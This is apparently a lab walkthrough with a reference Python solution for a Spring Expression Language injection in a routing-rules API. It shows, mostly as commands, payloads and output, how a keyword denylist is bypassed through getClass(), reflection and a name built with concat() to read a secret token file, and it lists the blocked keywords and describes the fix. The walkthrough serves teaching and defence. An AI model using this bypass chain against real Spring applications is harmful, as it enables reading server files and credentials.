# Walkthrough: Routing rules v3 (REST-VH-03)

**Engine:** Spring Expression Language (spring-expression 6.2.1) on Java 21 (worker `api-vh-routing`) ·
**Account:** `priya.raman` · **API:** REST v3 (preview), `http://127.0.0.1:8580/api/v3`

## 1. The rule format

Sign in as `priya.raman` and copy the key from **My account → API access**. The v3 document describes
`POST /api/v3/routing/rules:test`: a rule's conditions sit in `when.all[]` or `when.any[]`, each one an `expr`.

```bash
export KEY=<your key from /account>
t() { curl -s -w "  [%{http_code}]\n" http://127.0.0.1:8580/api/v3/routing/rules:test -H "X-API-Key: $KEY" \
        -H "Content-Type: application/json" -d "$1"; }
t '{"when":{"all":[{"expr":"amount > 25000"},{"expr":"costCenter matches '"'"'FIN-.*'"'"'"}]}}'
```

```
{"combinator":"all","conditions":[{"met":false,"path":"when.all[0].expr","value":false},{"met":false,"path":"when.all[1].expr","value":false}],"matched":false,"request":"PR-2026-0046"}  [200]
```

Each condition's **value** comes back, not only whether it was met.

## 2. What evaluates it, and what is refused

```bash
t '{"when":{"all":[{"expr":"amount >"}]}}'
# {"error":{"code":"invalid_condition","message":"when.all[0].expr: condition error: Expression [amount >] @7: EL1042E: Problem parsing right operand"}}  [422]
t '{"when":{"all":[{"expr":"requester.length()"}]}}'
# {"combinator":"all","conditions":[{"met":false,"path":"when.all[0].expr","value":12}],"matched":false,"request":"PR-2026-0046"}  [200]
```

`EL1042E` is Spring Expression Language, and a method call on a property works: this is not a read-only data
binding. The usual ways into the runtime are refused by the API firewall, which names its rule:

```bash
t '{"when":{"all":[{"expr":"T(java.lang.Math).max(1, 2)"}]}}'      # 403 RT-3001
t '{"when":{"all":[{"expr":"T (java.lang.Math).max(1, 2)"}]}}'     # 403 RT-3001
t '{"when":{"all":[{"expr":"new java.util.Date()"}]}}'             # 403 RT-3006
```

```
{"error":{"code":"request_blocked","message":"The request was blocked by the API firewall (rule RT-3001).","rule":"RT-3001"}}  [403]
```

Trying the other words gives the whole list: `T(` (`RT-3001`), `forName` (`RT-3002`), `Runtime` (`RT-3003`),
`ProcessBuilder` (`RT-3004`), `exec` (`RT-3005`) and `new ` (`RT-3006`), case-insensitive, with whitespace removed
before matching, and at most 500 characters. Behind the firewall, the rules service also resolves only
`java.lang.Math` and `java.time.*` for `T(...)`.

## 3. Types through an instance

A type reference is one way to a class; every value has `getClass()`:

```bash
t "{\"when\":{\"all\":[{\"expr\":\"''.getClass()\"}]}}"
# {"combinator":"all","conditions":[{"met":false,"path":"when.all[0].expr","value":"class java.lang.String"}],"matched":false,"request":"PR-2026-0046"}  [200]
t "{\"when\":{\"all\":[{\"expr\":\"''.getClass().forName('java.lang.System')\"}]}}"
# 403 RT-3002
```

`forName` is refused as a word, but `Class.forName` is also a `Method` object, reachable by a name built at run time:

```bash
t "{\"when\":{\"all\":[{\"expr\":\"''.getClass().getClass().getMethod('for'.concat('Name'), ''.getClass())\"}]}}"
```

```
{"combinator":"all","conditions":[{"met":false,"path":"when.all[0].expr","value":"public static java.lang.Class java.lang.Class.forName(java.lang.String) throws java.lang.ClassNotFoundException"}],"matched":false,"request":"PR-2026-0046"}  [200]
```

`invoke(null, 'java.nio.file.Files')` on that method returns the `Files` class without a `T(` and without the type
allowlist ever being asked.

## 4. Read the node token

```bash
F="''.getClass().getClass().getMethod('for'.concat('Name'),''.getClass())"
E="$F.invoke(null,'java.nio.file.Files').readString($F.invoke(null,'java.nio.file.Paths').get('/srv/worker/secrets/node-token'))"
t "{\"when\":{\"all\":[{\"expr\":\"$E\"}]}}"
```

```
{"combinator":"all","conditions":[{"met":false,"path":"when.all[0].expr","value":"e446c0994d70f2acfd1dc1106f377e59"}],"matched":false,"request":"PR-2026-0046"}  [200]
```

The condition is 261 characters and matches no firewall rule. `value` is the 32-hex node token of the routing
service, and the lab page reports *The rendering node's private token was read and returned by routing.rule_test*.

## 5. Why it works

`routing_rule_test()` screens the body with the `RT` rule set and sends each condition with its path to
`api-vh-routing`. `evaluateVulnerable()` evaluates it with `StandardEvaluationContext` and a `RoutingTypeLocator`.
The type locator governs only `T(...)` references; method calls on values, including `java.lang.Class` and
`java.lang.reflect.Method`, stay open, and string literals build any name the denylist knows.

## 6. The fix

On the patched build:

```bash
t "{\"when\":{\"all\":[{\"expr\":\"''.getClass().getName()\"}]}}"
# {"error":{"code":"invalid_condition","message":"when.all[0].expr: the condition is not valid: unsupported expression."}}  [422]
```

`evaluateSecure()` uses `SimpleEvaluationContext.forReadOnlyDataBinding()` (the purchase request's properties and
operators only: no types, constructors, methods or reflection) and requires a Boolean. The rule from step 1 still
answers the same.

## 7. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580
```

```
[0] signed in as priya.raman; API key nfk_f66c…
[1] v3 OpenAPI: POST /api/v3/routing/rules:test
    a rule: 200 matched=False
[2] amount > : 422 when.all[0].expr: condition error: Expression [amount >] @7: EL1042E: Problem parsing right operand
    T(java.lang.Math).max(1, 2): 403 RT-3001
    new java.io.File('/'): 403 RT-3006
[3] ''.getClass().getName() = java.lang.String
    ''.getClass().getClass().getMethod('for'.concat('Name'),''.getClass()) = public static java.lang.Class java.lang.Class.forName(java.lang.String) throws java.lang.ClassNotFoundException
[4] condition value: e446c0994d70f2acfd1dc1106f377e59  (261 characters, no firewall rule matched)
OBJECTIVE: node token of api-vh-routing: e446c0994d70f2acfd1dc1106f377e59
```

On the patched build it stops with `BLOCKED at step 3: methods on values are not evaluated` and exits with status 1.

The full script (`solution.py`, Python 3 standard library only):

```python
#!/usr/bin/env python3
"""REST-VH-03 Routing rules v3: a type allowlist that forgets getClass(). Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

A routing rule's conditions sit in a nested argument (when.all[].expr). The API firewall refuses T(, "new ",
forName, Runtime, ProcessBuilder and exec (case-insensitive, whitespace removed), and the rules service only lets
T(...) name java.lang.Math and java.time types. Methods on values are not restricted, so the script reaches
Class.forName through ''.getClass().getClass().getMethod(...) with the method name built at run time, then reads
the node token with Files.readString. Python 3 standard library only. Exit status 0: the node token was returned;
1: a step was blocked (the patched build stops at step 3).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

RULES = "/api/v3/routing/rules:test"
TOKEN_FILE = "/srv/worker/secrets/node-token"
# Class.forName, found on the Class object itself: no T(, no "forName" in the request.
FOR_NAME = "''.getClass().getClass().getMethod('for'.concat('Name'),''.getClass())"
READ_TOKEN = (f"{FOR_NAME}.invoke(null,'java.nio.file.Files')"
              f".readString({FOR_NAME}.invoke(null,'java.nio.file.Paths').get('{TOKEN_FILE}'))")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        return json.loads(self.text) if self.text else None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.app = app.rstrip("/")
        self.browser = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.browser.open(self.app + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.browser.open(self.app + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def api(self, method: str, path: str, body=None, headers: dict | None = None,
            content_type: str = "application/json") -> Response:
        hdrs = {"X-API-Key": self.key, **(headers or {})}
        data = None
        if body is not None:
            data = body.encode() if isinstance(body, str) else json.dumps(body).encode()
            hdrs["Content-Type"] = content_type
        req = urllib.request.Request(self.app + path, data=data, method=method, headers=hdrs)
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def test_rule(nf: NexaFlow, *exprs: str) -> Response:
    return nf.api("POST", RULES, {"when": {"all": [{"expr": e} for e in exprs]}})


def value_of(r: Response):
    return r.json()["conditions"][0]["value"]


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")

    # 1. The v3 document: a rule's conditions are in when.all[] / when.any[], each one an expr.
    doc = nf.api("GET", "/api/v3/openapi.json").json()
    print(f"[1] v3 OpenAPI: POST /api/v3{next(p for p in doc['paths'] if 'routing' in p)}")
    legit = nf.api("POST", RULES, {"request": "PR-2026-0042", "when": {"any": [
        {"expr": "amount > 25000"}, {"expr": "department == 'Finance'"}]}})
    print(f"    a rule: {legit.status} matched={legit.json().get('matched')}")

    # 2. What the engine and the firewall say.
    broken = test_rule(nf, "amount >")
    print(f"[2] amount > : {broken.status} {broken.json()['error']['message']}")
    for probe in ("T(java.lang.Math).max(1, 2)", "new java.io.File('/')"):
        r = test_rule(nf, probe)
        print(f"    {probe}: {r.status} {r.headers.get('X-Firewall-Rule')}")

    # 3. Methods on values: a Class object comes back, so the context is not a read-only data binding.
    r = test_rule(nf, "''.getClass().getName()")
    if r.status != 200 or value_of(r) != "java.lang.String":
        raise Blocked(f"step 3: methods on values are not evaluated ({r.status}: {r.text[:200]})")
    print("[3] ''.getClass().getName() = java.lang.String")
    r = test_rule(nf, FOR_NAME)
    print(f"    {FOR_NAME} = {value_of(r) if r.status == 200 else r.status}")

    # 4. Class.forName by reflection, then Files.readString(Paths.get(...)).
    r = test_rule(nf, READ_TOKEN)
    value = value_of(r) if r.status == 200 else None
    if not isinstance(value, str) or not re.fullmatch(r"[0-9a-f]{32}", value.strip()):
        raise Blocked(f"step 4: the file was not read ({r.status}: {r.text[:200]})")
    print(f"[4] condition value: {value.strip()}  ({len(READ_TOKEN)} characters, no firewall rule matched)")
    return value.strip()


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: node token of api-vh-routing: {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
